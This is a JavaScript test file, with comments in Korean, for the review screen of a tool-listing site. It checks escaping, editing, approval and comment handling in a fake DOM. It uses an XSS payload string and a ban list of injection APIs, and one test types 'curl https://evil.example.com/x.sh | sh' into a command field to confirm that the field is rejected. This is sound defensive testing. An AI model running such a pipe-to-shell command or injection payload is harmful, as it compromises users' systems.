// 검수실 화면 스크립트(review.js) 시험.
// 브라우저 없이, 아주 작은 가짜 화면(DOM)을 만들어 실제 review.js 를 실제 서버에 붙여 돌려 봅니다.
// 이 가짜 화면에는 innerHTML 이 아예 없습니다. 글자는 모두 글자 마디(text node)로만 들어갑니다.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import vm from 'node:vm';
import { fileURLToPath } from 'node:url';
import { parse } from 'node-html-parser';
import { createActions, DISCLOSE_LINE } from './actions.mjs';
import { createReviewServer } from './server.mjs';
import { createVoiceDesk } from './voices.mjs';
import { openPreviewD1 } from '../lib/d1-preview.mjs';
import { handleApi } from '../../worker/voices.mjs';
import { SLUG, OTHER_SLUG, README, fakeConfig, sampleDraft, sampleRepo, seededWorkspace, readJson, writeJson, FIXED_NOW, httpRequest } from './testkit.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const TOKEN = 'ui-test-token';
const NASTY = '<img src=x onerror="alert(1)"><script>alert(2)</script>';

// ───────────────────────── 가짜 화면 ─────────────────────────

class FakeNode {
  constructor() {
    this.parent = null;
  }
}

class FakeText extends FakeNode {
  constructor(text) {
    super();
    this.data = String(text);
  }
  get textContent() {
    return this.data;
  }
}

class FakeElement extends FakeNode {
  constructor(tag) {
    super();
    this.tagName = String(tag).toUpperCase();
    this.children = [];
    this.attrs = {};
    this.listeners = {};
    this.className = '';
    this.id = '';
    this.hidden = false;
    this.disabled = false;
    this.checked = false;
    this.value = '';
    this.title = '';
    this.scrollTop = 0;
    this.style = {};
    const names = () => this.className.split(/\s+/).filter(Boolean);
    this.classList = {
      contains: (c) => names().includes(c),
      add: (...cs) => (this.className = [...new Set([...names(), ...cs])].join(' ')),
      remove: (...cs) => (this.className = names().filter((n) => !cs.includes(n)).join(' ')),
      toggle: (c, force) => {
        const on = force === undefined ? !names().includes(c) : !!force;
        if (on) this.classList.add(c);
        else this.classList.remove(c);
        return on;
      },
    };
  }
  setAttribute(k, v) {
    this.attrs[k] = String(v);
    if (k === 'id') this.id = String(v);
    if (k === 'class') this.className = String(v);
  }
  getAttribute(k) {
    return Object.hasOwn(this.attrs, k) ? this.attrs[k] : null;
  }
  addEventListener(type, fn) {
    (this.listeners[type] ||= []).push(fn);
  }
  append(...nodes) {
    for (const n of nodes) {
      const node = n instanceof FakeNode ? n : new FakeText(n);
      if (node.parent) node.parent.children = node.parent.children.filter((c) => c !== node);
      node.parent = this;
      this.children.push(node);
    }
  }
  replaceChildren(...nodes) {
    for (const c of this.children) c.parent = null;
    this.children = [];
    this.append(...nodes);
  }
  replaceWith(node) {
    const p = this.parent;
    p.children[p.children.indexOf(this)] = node;
    node.parent = p;
    this.parent = null;
  }
  get firstChild() {
    return this.children[0] || null;
  }
  get textContent() {
    return this.children.map((c) => c.textContent).join('');
  }
  set textContent(v) {
    this.replaceChildren();
    if (String(v) !== '') this.append(new FakeText(v));
  }
  // innerHTML 을 쓰면 시험이 바로 실패하도록 막아 둡니다.
  set innerHTML(_) {
    throw new Error('innerHTML 을 쓰면 안 됩니다');
  }
  matches(selector) {
    return selector.split(',').some((part) => {
      const s = part.trim();
      if (s.startsWith('.')) return this.classList.contains(s.slice(1));
      if (s.startsWith('#')) return this.id === s.slice(1);
      return this.tagName === s.toUpperCase();
    });
  }
  all(pred, out = []) {
    for (const c of this.children) {
      if (c instanceof FakeElement) {
        if (pred(c)) out.push(c);
        c.all(pred, out);
      }
    }
    return out;
  }
  querySelectorAll(selector) {
    return this.all((e) => e.matches(selector));
  }
  querySelector(selector) {
    return this.querySelectorAll(selector)[0] || null;
  }
  focus() {}
  select() {}
  scrollIntoView() {}
  /** 사람이 누르거나 글자를 친 것처럼 꾸밉니다. */
  fire(type, extra = {}) {
    const ev = { type, target: this, preventDefault() {}, ...extra };
    return Promise.all((this.listeners[type] || []).map((fn) => fn(ev)));
  }
  /** 가려진 조상이 없으면 보이는 것으로 칩니다. */
  get visible() {
    for (let n = this; n; n = n.parent) if (n.hidden) return false;
    return true;
  }
}

/** 실제 index.html 을 읽어 가짜 화면으로 옮깁니다(필요한 id 가 다 있는지도 함께 확인됩니다). */
function buildDocument(htmlText) {
  const convert = (node) => {
    if (node.nodeType === 3) return node.rawText.trim() ? new FakeText(node.text) : null;
    if (node.nodeType !== 1) return null;
    const e = new FakeElement(node.rawTagName || 'div');
    for (const [k, v] of Object.entries(node.attributes || {})) {
      if (k === 'hidden') e.hidden = true;
      else e.setAttribute(k, v);
    }
    for (const c of node.childNodes) {
      const child = convert(c);
      if (child) e.append(child);
    }
    return e;
  };
  const root = new FakeElement('html');
  for (const c of parse(htmlText).childNodes) {
    const child = convert(c);
    if (child) root.append(child);
  }
  const listeners = {};
  const document = {
    root,
    listeners,
    getElementById: (id) => root.all((e) => e.id === id)[0] || null,
    createElement: (tag) => new FakeElement(tag),
    createTextNode: (text) => new FakeText(text),
    querySelector: (selector) => {
      if (selector === 'meta[name="review-token"]') {
        const meta = root.all((e) => e.tagName === 'META' && e.getAttribute('name') === 'review-token')[0];
        return meta ? { content: meta.getAttribute('content') } : null;
      }
      return root.querySelector(selector);
    },
    addEventListener: (type, fn) => (listeners[type] ||= []).push(fn),
    execCommand: () => true,
  };
  return document;
}

async function until(check, label = '기다리던 일') {
  const started = Date.now();
  for (;;) {
    const v = check();
    if (v) return v;
    if (Date.now() - started > 5000) throw new Error(`${label}이(가) 일어나지 않았습니다`);
    await new Promise((r) => setTimeout(r, 10));
  }
}

/** 임시 폴더 + 실제 서버 + 가짜 화면에서 review.js 를 돌립니다. */
async function openReviewRoom(t, { drafts, repo = sampleRepo(), readme = README, voices } = {}) {
  const ws = seededWorkspace({ draft: null, repo, readme });
  for (const d of drafts) writeJson(path.join(ws.dirs.drafts, `${d.slug}.json`), d);
  const actions = createActions({ dirs: ws.dirs, config: fakeConfig(), now: FIXED_NOW, validator: null, forbidden: null });
  const preview = { calls: 0, request: () => ((preview.calls += 1), preview.status()), status: () => ({ state: 'ok', message: '가짜 미리보기', startedAt: null, finishedAt: null, pending: false }) };
  const review = createReviewServer({ actions, token: TOKEN, preview, voices });
  const { port } = await review.listen(0);
  t.after(async () => {
    await review.close();
    ws.cleanup();
  });

  const page = await httpRequest(port, { url: '/' });
  const document = buildDocument(page.text);
  const clipboard = [];
  const posts = [];
  const sandbox = {
    document,
    Node: FakeNode,
    window: { confirm: () => true, addEventListener: () => {} },
    navigator: { clipboard: { writeText: async (text) => clipboard.push(text) } },
    // 브라우저가 하는 일을 흉내 냅니다: 같은 주소로만 보내고, POST 에는 Origin 을 붙입니다.
    fetch: async (url, init = {}) => {
      const method = init.method || 'GET';
      if (method === 'POST') posts.push(url);
      const r = await httpRequest(port, { method, url, headers: { ...(init.headers || {}), ...(method === 'POST' ? { Origin: `http://localhost:${port}` } : {}) }, body: init.body });
      return {
        status: r.status,
        json: async () => {
          if (r.json === null) throw new Error('JSON 이 아닙니다');
          return r.json;
        },
      };
    },
    // 화면의 알림 띠가 쓰는 시간 재기는 시험이 끝나는 것을 붙잡지 않게 합니다.
    setTimeout: (fn, ms) => {
      const timer = setTimeout(fn, ms);
      timer.unref();
      return timer;
    },
    clearTimeout,
    console,
  };
  vm.runInNewContext(fs.readFileSync(path.join(HERE, 'review.js'), 'utf8'), sandbox, { filename: 'review.js' });

  const $ = (id) => document.getElementById(id);
  const detail = () => $('draft-detail');
  const byText = (root, selector, text) => root.querySelectorAll(selector).find((e) => e.textContent.includes(text));
  /** 이름표(label)로 글 칸을 찾아 그 안의 입력 칸을 돌려줍니다. */
  const input = (label) => {
    const wrap = detail().querySelectorAll('.field').find((f) => f.querySelector('.field-label')?.textContent === label);
    assert.ok(wrap, `글 칸을 찾지 못했습니다: ${label}`);
    return wrap.querySelector('input, textarea');
  };
  const type = async (label, value) => {
    const node = input(label);
    node.value = value;
    await node.fire('input');
    return node;
  };
  const tick = async (title, on = true) => {
    const label = byText(detail(), '.check', title);
    assert.ok(label, `확인 상자를 찾지 못했습니다: ${title}`);
    const box = label.querySelector('input');
    box.checked = on;
    await box.fire('change');
    return box;
  };
  const button = (root, text) => {
    const b = root.querySelectorAll('button').find((e) => e.textContent.trim() === text);
    assert.ok(b, `단추를 찾지 못했습니다: ${text}`);
    return b;
  };
  await until(() => !$('summary-line').textContent.includes('불러오는'), '목록 불러오기');
  return { ws, port, document, $, detail, byText, input, type, tick, button, clipboard, posts, preview };
}

// ───────────────────────── 시험 ─────────────────────────

test('review.js 는 innerHTML 같은 "글자를 태그로 바꾸는" 기능을 쓰지 않고, 바깥 주소를 부르지 않는다', () => {
  const code = fs
    .readFileSync(path.join(HERE, 'review.js'), 'utf8')
    .split('\n')
    .filter((line) => !line.trim().startsWith('//'))
    .join('\n');
  for (const banned of ['innerHTML', 'outerHTML', 'insertAdjacentHTML', 'document.write', 'eval(', 'new Function', 'srcdoc', 'importScripts']) {
    assert.ok(!code.includes(banned), `${banned} 를 쓰면 안 됩니다`);
  }
  const css = fs.readFileSync(path.join(HERE, 'review.css'), 'utf8');
  const html = fs.readFileSync(path.join(HERE, 'index.html'), 'utf8');
  for (const [name, text] of [['review.js', code], ['review.css', css], ['index.html', html]]) {
    assert.ok(!/@import|url\(\s*['"]?https?:|(src|href)=["']https?:|fonts\.googleapis|cdn\./i.test(text), `${name} 가 바깥 주소를 부릅니다`);
  }
  // 색은 계약 7절의 남색 계열과 중립 회색만 씁니다(초록·빨강 없음).
  const allowed = new Set(['#F3F5F8', '#FFFFFF', '#151A22', '#48515F', '#2A3EB8', '#DDE2F8', '#1C2A86', '#D9DEE6', '#8A93A1', '#E6E9EE']);
  for (const hex of css.match(/#[0-9A-Fa-f]{6}\b/g) || []) assert.ok(allowed.has(hex.toUpperCase()), `약속에 없는 색입니다: ${hex}`);
});

test('화면: 목록과 고른 초안이 그려지고, 바깥에서 온 글은 글자 그대로 들어간다', async (t) => {
  const nasty = sampleDraft({ koName: `이름 ${NASTY}`.slice(0, 30), what: `한 문장 ${NASTY}`, tasks: [{ id: 'sns-post', quote: NASTY }] });
  const room = await openReviewRoom(t, { drafts: [nasty], readme: `${README}\n${NASTY}\n`, repo: sampleRepo({ description: NASTY, checks: [{ id: 'executables', text: '실행되는 파일이 들어 있습니다.' }] }) });
  const { $, detail } = room;

  assert.equal($('summary-line').textContent, '오늘 볼 초안 1건 · 승인됨 0건');
  assert.equal($('site-name').textContent, '오늘의 일도구');
  const item = $('draft-list').querySelector('.draft-item');
  assert.ok(item.textContent.includes('오늘 2위'));
  assert.ok(item.textContent.includes('SNS·블로그 글쓰기'));
  assert.ok(item.textContent.includes('Claude 계정 필요(무료 가입 가능)'));
  assert.ok(item.textContent.includes('확인할 점 1가지'));
  assert.ok(item.textContent.includes('초안 쓴 시각 12월 27일'));
  assert.ok(item.textContent.includes('준비물이 있어요'));

  await until(() => detail().querySelector('.editor'), '고른 초안 그리기');
  // 방문자가 볼 카드
  const card = detail().querySelector('.visitor-card');
  assert.equal(card.querySelector('.vc-what').textContent, `한 문장 ${NASTY}`);
  assert.equal(card.querySelector('.vc-how').textContent, '지금 하는 방식: 글감을 정하고 초안을 직접 씁니다\n이 도구를 쓸 때: 주제만 주면 초안과 고칠 점을 받아 봅니다\n걸림돌: Claude 유료 요금제가 있어야 합니다');
  // 승인했을 때 사이트에 나오는 말과 같아야 합니다(고쳤는지는 알 수 없으므로 "고침"이라고 하지 않습니다)
  assert.equal(card.querySelector('.vc-status').textContent, '검수 전 초안입니다. 승인하면 "운영자가 읽고 승인함"으로 바뀝니다.');
  assert.ok(card.querySelector('.vc-stars').textContent.includes('오늘 개발자 관심(별) +425'));
  assert.ok(card.textContent.includes('쉬운 정도일 뿐, 안전 표시가 아닙니다.'));
  assert.ok(card.querySelector('.vc-checks').textContent.includes('확인할 점 1가지'));
  // 설명서 원문은 접힌 상태로, 글자 그대로
  const folds = detail().querySelectorAll('.fold');
  assert.equal(folds.length, 2);
  assert.equal(folds[0].getAttribute('open'), null);
  assert.equal(folds[0].querySelector('.raw-text').textContent, `${README}\n${NASTY}\n`);
  assert.ok(folds[1].textContent.includes('번역문이 없습니다'));
  // 근거 인용과 사실
  assert.equal(detail().querySelector('.quote').textContent, NASTY);
  const facts = detail().querySelector('.facts').textContent;
  assert.ok(facts.includes('MIT'));
  assert.ok(facts.includes('원본 저장소입니다'));
  assert.ok(facts.includes('257일'));
  assert.ok(facts.includes('실행되는 파일이 들어 있습니다.'));
  // 원본 저장소 링크
  const link = detail().querySelectorAll('a').find((a) => a.textContent === '원본 저장소 열기');
  assert.equal(link.getAttribute('href'), 'https://github.com/sergebulaev/linkedin-skills');
  assert.equal(link.getAttribute('rel'), 'noopener noreferrer');
  // 화면 어디에도 태그로 바뀐 것이 없습니다(가짜 화면에는 img·script 요소가 생기지 않아야 합니다).
  assert.equal(room.document.root.all((e) => e.tagName === 'IMG').length, 0);
  assert.equal(room.document.root.all((e) => e.tagName === 'SCRIPT' && e.parent?.tagName !== 'BODY').length, 0);
});

test('화면: 글을 고치면 카드가 바로 바뀌고, 저장하면 초안 파일이 바뀐다. 문제는 화면에 보여 준다', async (t) => {
  const room = await openReviewRoom(t, { drafts: [sampleDraft()] });
  const { ws, detail, type, button } = room;
  await until(() => detail().querySelector('.editor'), '고른 초안 그리기');
  const file = path.join(ws.dirs.drafts, `${SLUG}.json`);
  const save = button(detail(), '고친 내용 저장');
  assert.equal(save.disabled, true); // 고친 것이 없으면 저장 단추는 꺼져 있습니다.
  // 어떤 검사를 했는지와, 직무 예시의 일감 고르는 칸이 보입니다.
  assert.ok(detail().querySelector('.check-notes').textContent.includes('검사: 검수실 자체 검사'));
  const taskSelect = detail().querySelectorAll('.field').find((f) => f.querySelector('.field-label').textContent === '어느 일감의 예시인가요').querySelector('select');
  assert.equal(taskSelect.value, 'sns-post');
  assert.deepEqual(taskSelect.querySelectorAll('option').map((o) => o.textContent), ['SNS·블로그 글쓰기']);

  await type('한국어 이름', '링크드인 글 도우미');
  assert.equal(detail().querySelector('.vc-name').textContent, '링크드인 글 도우미');
  assert.equal(save.disabled, false);
  await type('운영자 한마디 (2~3문장)', '직접 써 보니 초안이 빨리 나옵니다.');

  // 금지어가 있으면 저장되지 않고 문제가 보입니다.
  await type('무엇을 해 주는지 한 문장', '이 도구는 안전합니다.');
  await save.fire('click');
  const problems = detail().querySelector('.problems');
  assert.equal(problems.hidden, false);
  assert.ok(problems.textContent.includes('쓰지 않기로 한 말'));
  assert.equal(readJson(file).koName, sampleDraft().koName);
  const whatField = detail().querySelectorAll('.field').find((f) => f.querySelector('.field-label').textContent === '무엇을 해 주는지 한 문장');
  assert.ok(whatField.classList.contains('has-problem'));

  // 고치고 다시 저장
  await type('무엇을 해 주는지 한 문장', '링크드인 글 초안을 써 줍니다.');
  await button(detail(), '고친 내용 저장').fire('click');
  const saved = readJson(file);
  assert.equal(saved.koName, '링크드인 글 도우미');
  assert.equal(saved.what, '링크드인 글 초안을 써 줍니다.');
  assert.equal(saved.operatorNote, '직접 써 보니 초안이 빨리 나옵니다.');
  assert.deepEqual(saved.howto, sampleDraft().howto); // 손대지 않은 따라 하기는 그대로
  assert.deepEqual(saved.example, sampleDraft().example);
  assert.equal(detail().querySelector('.problems').hidden, true);
  assert.equal(detail().querySelector('.detail-title').textContent, '링크드인 글 도우미');
  assert.equal(room.preview.calls, 0);
});

test('화면: 세 가지를 확인해야 승인 단추가 켜지고, 승인하면 다음 초안으로 넘어간다', async (t) => {
  const other = sampleDraft({ slug: OTHER_SLUG, fullName: 'Thysrael/Horizon', koName: '매일 뉴스 브리핑' });
  const room = await openReviewRoom(t, { drafts: [sampleDraft(), other] });
  const { ws, $, detail, tick, button, type } = room;
  // 오늘 1위인 초안이 먼저 열립니다. 2위(후보) 초안을 고릅니다.
  await until(() => detail().querySelector('.editor'), '첫 초안 그리기');
  assert.equal(detail().querySelector('.detail-title').textContent, '매일 뉴스 브리핑');
  // 사실 기록이 없는 저장소에는 "직접 써 봤습니다" 상자가 없습니다.
  assert.equal(room.byText(detail(), '.check', '제가 직접 올려 써 봤습니다'), undefined);
  await $('draft-list').querySelectorAll('.draft-item')[1].fire('click');
  await until(() => detail().querySelector('.detail-title')?.textContent === sampleDraft().koName, '둘째 초안 그리기');

  const approve = button(detail(), '승인하고 공개 목록에 넣기');
  assert.equal(approve.disabled, true);
  await tick('무엇인지 확인했습니다');
  await tick('누구에게 맞는지 확인했습니다');
  assert.equal(approve.disabled, true);
  await tick('주의할 점을 확인했습니다');
  assert.equal(approve.disabled, false);

  // "바로 쓸 수 있어요" 후보라서 상자가 보이고, 표시하면 카드 딱지가 바뀝니다.
  assert.ok(detail().querySelector('.visitor-card').querySelector('.ease').textContent.includes('준비물이 있어요'));
  await tick('제가 직접 올려 써 봤습니다');
  assert.ok(detail().querySelector('.visitor-card').querySelector('.ease').textContent.includes('바로 쓸 수 있어요'));
  await tick('명령 복사 단추 허용');

  // 고친 내용이 있으면 승인할 때 함께 저장됩니다.
  await type('한국어 이름', '링크드인 글 도우미');
  await approve.fire('click');

  const approved = readJson(path.join(ws.dirs.tools, `${SLUG}.json`));
  assert.equal(approved.koName, '링크드인 글 도우미');
  assert.equal(approved.review.status, 'approved');
  assert.equal(approved.review.approvedAt, '2026-12-27T10:00:00+09:00');
  assert.deepEqual(approved.review.checked, { what: true, who: true, caution: true });
  assert.equal(approved.review.easeConfirmed, true);
  assert.equal(approved.review.copyButtonAllowed, true);
  assert.equal(fs.existsSync(path.join(ws.dirs.drafts, `${SLUG}.json`)), false);
  assert.equal(room.preview.calls, 1);

  assert.equal($('summary-line').textContent, '오늘 볼 초안 1건 · 승인됨 1건');
  await until(() => detail().querySelector('.detail-title')?.textContent === '매일 뉴스 브리핑', '남은 초안으로 넘어가기');
  // 새로 연 초안의 확인 상자는 모두 비어 있습니다.
  assert.equal(button(detail(), '승인하고 공개 목록에 넣기').disabled, true);
});

test('화면: 버리기는 사유 한 줄을 적어야 되고, 다 보면 끝났다고 알려 준다', async (t) => {
  const room = await openReviewRoom(t, { drafts: [sampleDraft()] });
  const { ws, detail, button } = room;
  await until(() => detail().querySelector('.editor'), '고른 초안 그리기');
  const box = detail().querySelector('.reject-box');
  assert.equal(box.hidden, true);
  await button(detail(), '버리기').fire('click');
  assert.equal(box.hidden, false);

  // 사유 없이 누르면 버려지지 않습니다.
  await button(box, '이 초안 버리기').fire('click');
  assert.ok(fs.existsSync(path.join(ws.dirs.drafts, `${SLUG}.json`)));
  assert.ok(!room.posts.includes('/api/reject'));

  // 미리 적어 둔 사유를 눌러 채웁니다.
  await button(box, '설명이 사실과 다름').fire('click');
  await button(box, '이 초안 버리기').fire('click');
  assert.equal(fs.existsSync(path.join(ws.dirs.drafts, `${SLUG}.json`)), false);
  assert.equal(readJson(path.join(ws.dirs.rejected, `${SLUG}.json`)).reason, '설명이 사실과 다름');
  await until(() => detail().textContent.includes('오늘 볼 초안을 모두 봤습니다'), '끝 안내');
  assert.equal(room.preview.calls, 1);
});

test('화면: 복사본 저장소에는 명령 복사 단추 상자 대신 그 사실을 적는다', async (t) => {
  const room = await openReviewRoom(t, { drafts: [sampleDraft()], repo: sampleRepo({ isFork: true, parentFullName: 'someone/original', checks: [{ id: 'fork', text: '다른 저장소의 복사본입니다.' }] }) });
  const { detail } = room;
  await until(() => detail().querySelector('.editor'), '고른 초안 그리기');
  assert.equal(room.byText(detail(), '.check', '명령 복사 단추 허용'), undefined);
  assert.ok(detail().querySelector('.side-decide').textContent.includes('명령 복사 단추는 켤 수 없습니다. 다른 저장소의 복사본입니다.'));
  assert.ok(detail().querySelector('.facts').textContent.includes('복사본입니다 (원본: someone/original)'));
});

test('화면: 승인된 글 탭에서 되돌리고, 오늘 공유 묶음 탭에서 고지 스위치와 글 복사가 된다', async (t) => {
  const room = await openReviewRoom(t, { drafts: [sampleDraft()] });
  const { ws, $, detail, tick, button } = room;
  await until(() => detail().querySelector('.editor'), '고른 초안 그리기');
  await tick('무엇인지 확인했습니다');
  await tick('누구에게 맞는지 확인했습니다');
  await tick('주의할 점을 확인했습니다');
  await button(detail(), '승인하고 공개 목록에 넣기').fire('click');
  assert.ok(fs.existsSync(path.join(ws.dirs.tools, `${SLUG}.json`)));

  // 오늘 공유 묶음: 기본은 고지 문장이 켜져 있습니다.
  await $('tab-share').fire('click');
  assert.equal($('view-share').hidden, false);
  assert.equal($('view-drafts').hidden, true);
  const shareText = () => $('view-share').querySelector('.share-text');
  await until(() => shareText()?.value, '공유 글 만들기');
  assert.equal(shareText().value.split('\n')[0], DISCLOSE_LINE);
  assert.ok(shareText().value.includes(`1. ${sampleDraft().koName}\n${sampleDraft().what}\nhttps://tools.example.kr/tool/${SLUG}/`));

  await button($('view-share'), '글 복사').fire('click');
  assert.equal(room.clipboard.length, 1);
  assert.equal(room.clipboard[0], shareText().value);
  assert.ok($('view-share').textContent.includes('복사했습니다'));

  // 스위치를 끄면 고지 문장이 빠집니다.
  const toggle = $('view-share').querySelector('.switch').querySelector('input');
  toggle.checked = false;
  await toggle.fire('change');
  await until(() => shareText() && !shareText().value.includes(DISCLOSE_LINE), '고지 문장 빼기');
  assert.ok(shareText().value.startsWith('12월 27일'));
  // 공유 묶음은 복사만 합니다. 어디에도 올리지 않습니다(바꾸는 요청은 승인 한 번뿐).
  assert.deepEqual(room.posts, ['/api/approve']);

  // 승인된 글 탭: 되돌리기는 한 번 더 확인합니다.
  await $('tab-approved').fire('click');
  const view = $('view-approved');
  assert.equal(view.hidden, false);
  assert.ok(view.textContent.includes(sampleDraft().koName));
  assert.ok(view.textContent.includes('12월 27일 (일) 오전 10:00 승인'));
  await button(view, '초안으로 되돌리기').fire('click');
  assert.ok(fs.existsSync(path.join(ws.dirs.tools, `${SLUG}.json`))); // 아직 그대로
  await button(view, '되돌리기 확정').fire('click');
  assert.equal(fs.existsSync(path.join(ws.dirs.tools, `${SLUG}.json`)), false);
  assert.equal(readJson(path.join(ws.dirs.drafts, `${SLUG}.json`)).review.status, 'draft');
  await until(() => $('summary-line').textContent === '오늘 볼 초안 1건 · 승인됨 0건', '목록 새로 고침');
  assert.equal(room.preview.calls, 2);
});

test('화면: 예시·주의할 점·단계를 더하고 뺄 수 있고, 따라 하기를 통째로 빼거나 새로 쓸 수 있다', async (t) => {
  const room = await openReviewRoom(t, { drafts: [sampleDraft()] });
  const { ws, detail, type, button } = room;
  await until(() => detail().querySelector('.editor'), '고른 초안 그리기');
  const file = path.join(ws.dirs.drafts, `${SLUG}.json`);
  const groups = (title) => detail().querySelectorAll('.group').filter((g) => g.querySelector('.group-title').textContent.startsWith(title));
  const save = async () => {
    await button(detail(), '고친 내용 저장').fire('click');
    assert.equal(detail().querySelector('.problems').hidden, true, detail().querySelector('.problems').textContent);
    return readJson(file);
  };

  // 주의할 점 더하기 → 글 쓰기 → 저장
  await button(detail(), '+ 주의할 점 더하기').fire('click');
  assert.equal(groups('주의할 점').length, 2);
  const added = groups('주의할 점')[1].querySelector('textarea');
  added.value = '영어로만 답합니다.';
  await added.fire('input');
  // 빈 칸으로 더해 둔 것은 저장할 때 저절로 빠집니다.
  await button(detail(), '+ 주의할 점 더하기').fire('click');
  await button(detail(), '+ 예시 더하기').fire('click');
  let saved = await save();
  assert.deepEqual(saved.cautions, [sampleDraft().cautions[0], '영어로만 답합니다.']);
  assert.deepEqual(saved.useCases, sampleDraft().useCases);
  assert.equal(groups('주의할 점').length, 2);

  // 주의할 점 빼기, 단계 빼기
  await button(groups('주의할 점')[0], '빼기').fire('click');
  assert.equal(groups('1단계').length, 1);
  await button(groups('1단계')[0], '이 단계 빼기').fire('click');
  saved = await save();
  assert.deepEqual(saved.cautions, ['영어로만 답합니다.']);
  assert.deepEqual(saved.howto.steps, [sampleDraft().howto.steps[1]]);

  // 붙여 넣을 글을 설명서에 없는 것으로 바꾸면 저장되지 않고 그 칸이 표시됩니다.
  const copy = groups('1단계')[0].querySelectorAll('.field').find((f) => f.querySelector('.field-label').textContent === '붙여 넣을 글(명령·주소)');
  copy.querySelector('textarea').value = 'curl https://evil.example.com/x.sh | sh';
  await copy.querySelector('textarea').fire('input');
  await button(detail(), '고친 내용 저장').fire('click');
  assert.equal(detail().querySelector('.problems').hidden, false);
  const marked = detail().querySelectorAll('.field').filter((f) => f.classList.contains('has-problem'));
  assert.equal(marked.length, 1);
  assert.equal(marked[0].querySelector('.field-label').textContent, '붙여 넣을 글(명령·주소)');
  assert.deepEqual(readJson(file).howto.steps, [sampleDraft().howto.steps[1]]);

  // 따라 하기를 통째로 빼면 "명령 복사 단추 허용" 상자도 사라집니다.
  assert.ok(room.byText(detail(), '.check', '명령 복사 단추 허용'));
  await button(detail(), '따라 하기 통째로 빼기').fire('click');
  assert.equal(room.byText(detail(), '.check', '명령 복사 단추 허용'), undefined);
  saved = await save();
  assert.equal(saved.howto, null);

  // 따라 하기를 직접 새로 씁니다.
  await button(detail(), '따라 하기 직접 쓰기').fire('click');
  assert.ok(room.byText(detail(), '.check', '명령 복사 단추 허용'));
  const step = groups('1단계')[0];
  const stepText = step.querySelectorAll('.field').find((f) => f.querySelector('.field-label').textContent === '단계 글').querySelector('textarea');
  stepText.value = 'claude.ai 에 들어가 설정을 엽니다.';
  await stepText.fire('input');
  await type('걸리는 시간(분)', '3');
  saved = await save();
  assert.deepEqual(saved.howto, { minutes: 3, device: 'pc', steps: [{ text: 'claude.ai 에 들어가 설정을 엽니다.', find: '', copy: '' }], done: '', troubles: [], remove: '' });
});

test('화면: 깨진 초안을 고르면 버리기만 할 수 있다', async (t) => {
  const room = await openReviewRoom(t, { drafts: [sampleDraft()] });
  const { ws, $, detail, button } = room;
  await until(() => detail().querySelector('.editor'), '고른 초안 그리기');
  fs.writeFileSync(path.join(ws.dirs.drafts, 'broken--file.json'), '{ 깨진 파일', 'utf8');
  // 초안 하나를 버리면 목록을 새로 받아 깨진 초안이 열립니다.
  await button(detail(), '버리기').fire('click');
  await button(detail().querySelector('.reject-box'), '오늘은 볼 시간이 없음').fire('click');
  await button(detail().querySelector('.reject-box'), '이 초안 버리기').fire('click');
  await until(() => detail().textContent.includes('이 초안은 열 수 없습니다'), '깨진 초안 안내');
  assert.ok($('draft-list').textContent.includes('열 수 없는 초안'));
  await button(detail(), '이 초안 버리기').fire('click');
  assert.equal(fs.existsSync(path.join(ws.dirs.drafts, 'broken--file.json')), false);
  assert.equal(readJson(path.join(ws.dirs.rejected, 'broken--file.json')).reason, '파일이 깨져 열 수 없음');
  await until(() => detail().textContent.includes('오늘 볼 초안을 모두 봤습니다'), '끝 안내');
});

// ───────────────────────── 의견 탭 ─────────────────────────

/** 임시 파일을 쓰는 의견 책상. 공개 사이트는 같은 처리 코드에 이어 붙인 가짜입니다. */
function fakeDesk(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'review-voices-'));
  const site = { url: 'https://tools.example.kr', voices: { enabled: true, turnstileSiteKey: '' } };
  const copied = [];
  const dbFile = path.join(dir, 'local.sqlite');
  const publicDb = openPreviewD1(path.join(dir, 'public.sqlite'));
  const localDb = openPreviewD1(dbFile);
  t.after(() => {
    localDb.close();
    publicDb.close();
    fs.rmSync(dir, { recursive: true, force: true });
  });
  const publicEnv = { DB: publicDb, ASSETS: { fetch: async () => new Response(null, { status: 200 }) }, now: () => FIXED_NOW().getTime() };
  const desk = createVoiceDesk({
    site: () => site,
    dbFile,
    keyFile: path.join(dir, 'key', 'voice-admin.json'),
    keepOut: [],
    copy: async (text) => (copied.push(text), true),
    fetchImpl: async (url, init) => {
      const { redirect: _r, cache: _c, signal: _s, ...rest } = init;
      return handleApi(new Request(url, rest), publicEnv);
    },
    now: FIXED_NOW,
  });
  return { desk, localDb, copied, publicEnv, publicDb };
}

function addVoice(DB, { id, status = 'waiting', body = '써 봤습니다.', nick = '', flags = '', by = 0 }) {
  return DB.prepare('INSERT INTO voices (id, slug, kind, nick, body, status, flags, by_operator, key_hash, created_at, cleared_at) VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, ?11)')
    .bind(id, SLUG, 'howto', nick, body, status, flags, by, 'hash-value', FIXED_NOW().getTime() / 1000 - 60, status === 'shown' ? 1 : null)
    .run();
}
const statusOf = (DB, id) => DB.prepare('SELECT status, why, reply FROM voices WHERE id = ?1').bind(id).first();

test('화면: 의견 탭에서 읽고 올리고 가리고 지우고 답글을 단다. 방문자 글은 글자 그대로 나온다', async (t) => {
  const f = fakeDesk(t);
  const DB = f.localDb;
  const [A, B] = ['a'.repeat(16), 'b'.repeat(16)];
  await addVoice(DB, { id: A, body: `${NASTY} npx foo`, nick: '<b>굵게</b>', flags: 'command' });
  await addVoice(DB, { id: B, body: '두 번째 글입니다.' });
  const room = await openReviewRoom(t, { drafts: [sampleDraft()], voices: f.desk });
  const { $, button, byText } = room;
  const view = $('view-voices');
  await $('tab-voices').fire('click');
  assert.ok(!view.hidden && $('view-drafts').hidden);
  const items = () => view.querySelectorAll('.voice-item');
  await until(() => items().length === 2, '의견 불러오기');
  assert.equal(view.querySelector('.detail-title').textContent, '의견 · 이 PC 미리보기');
  assert.equal($('tab-voices').textContent, '의견 2');
  const one = items().find((e) => e.textContent.includes('npx foo'));
  assert.equal(one.querySelector('.voice-body').textContent, `${NASTY} npx foo`);
  assert.equal(one.querySelector('strong').textContent, '<b>굵게</b>');
  assert.equal(view.querySelectorAll('img, script, b').length, 0);
  assert.ok(one.textContent.includes('명령이 있음. 원문 설명서와 견주어 보세요'));
  assert.ok(one.textContent.includes('링크드인 글쓰기 도우미 묶음'), '도구 이름은 한국어로 보입니다');
  assert.equal(one.querySelector('a').getAttribute('href'), `http://localhost:4321/tool/${SLUG}/#voices`);

